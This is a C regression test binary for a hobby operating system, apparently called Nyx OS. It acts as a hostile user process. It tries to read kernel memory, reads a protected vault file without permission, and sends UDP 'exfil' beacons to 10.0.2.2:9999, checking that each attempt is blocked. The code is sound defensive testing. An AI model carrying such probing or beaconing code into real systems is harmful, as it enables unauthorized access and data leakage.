#include "nyx.h"

/*
 * Mallory - Hostile Ring 3 regression binary for Nyx OS v4.1.
 * Modes (via SYS_GET_ARGS):
 *   mem    - Reads higher-half kernel memory (0xffffffff80000000); must trigger
 *            #PF and terminate ONLY mallory while desktop/shell keep running.
 *   vault  - Attempts to read /etc/vault.bin without CAP_FS_READ; must return
 *            -EPERM and raise the unspoofable Permission Request sheet.
 *   beacon - Attempts outbound UDP beacon packets to 10.0.2.2:9999; must be
 *            blocked when CAP_NET is absent or Ghost Mode is ON.
 */
int main(void) {
    char mode[32];
    nyx_memset(mode, 0, sizeof(mode));
    (void)nyx_get_args(mode, sizeof(mode));

    nyx_print("  [mallory] pid=");
    nyx_print_dec(nyx_get_pid());
    nyx_print(" mode=");
    nyx_print((mode[0] != '\0') ? mode : "(none)");
    nyx_print("\n");

    if (nyx_strcmp(mode, "mem") == 0) {
        nyx_print("  [mallory] probing kernel address 0xffffffff80000000...\n");
        volatile uint64_t *kptr = (volatile uint64_t *)0xffffffff80000000ULL;
        uint64_t leaked = *kptr;
        /* Should NEVER reach here! */
        nyx_print("  [FAIL][mallory] LEAKED kernel value=");
        nyx_print_hex(leaked);
        nyx_print("\n");
        return 1;
    }

    if (nyx_strcmp(mode, "vault") == 0) {
        char buf[128];
        nyx_memset(buf, 0, sizeof(buf));
        nyx_print("  [mallory] attempting unauthorized read of /etc/vault.bin...\n");
        int64_t rc = nyx_fs_read("/etc/vault.bin", buf, sizeof(buf));
        if (rc == -1) {
            nyx_print("  [OK][mallory] vault read denied (-EPERM)\n");
            return 0;
        }
        nyx_print("  [FAIL][mallory] vault read returned ");
        nyx_print_dec((uint64_t)(rc < 0 ? 0 : rc));
        nyx_print(" bytes!\n");
        return 1;
    }

    if (nyx_strcmp(mode, "beacon") == 0) {
        static const char payload[] = "MALLORY-BEACON-EXFIL";
        uint32_t target_ip = 0x0A000202U; /* 10.0.2.2 */
        int blocked = 0;
        for (int i = 0; i < 3; i++) {
            int64_t rc = nyx_net_udp_send(target_ip, 9999, payload, nyx_strlen(payload));
            if (rc < 0) {
                blocked++;
            }
            nyx_yield();
        }
        if (blocked == 3) {
            nyx_print("  [OK][mallory] all 3 UDP beacons blocked (3/3)\n");
            return 0;
        }
        nyx_print("  [mallory] UDP beacon sent (blocked=");
        nyx_print_dec((uint64_t)blocked);
        nyx_print("/3)\n");
        return 1;
    }

    nyx_print("  [mallory] usage: mallory <mem|vault|beacon>\n");
    return 0;
}
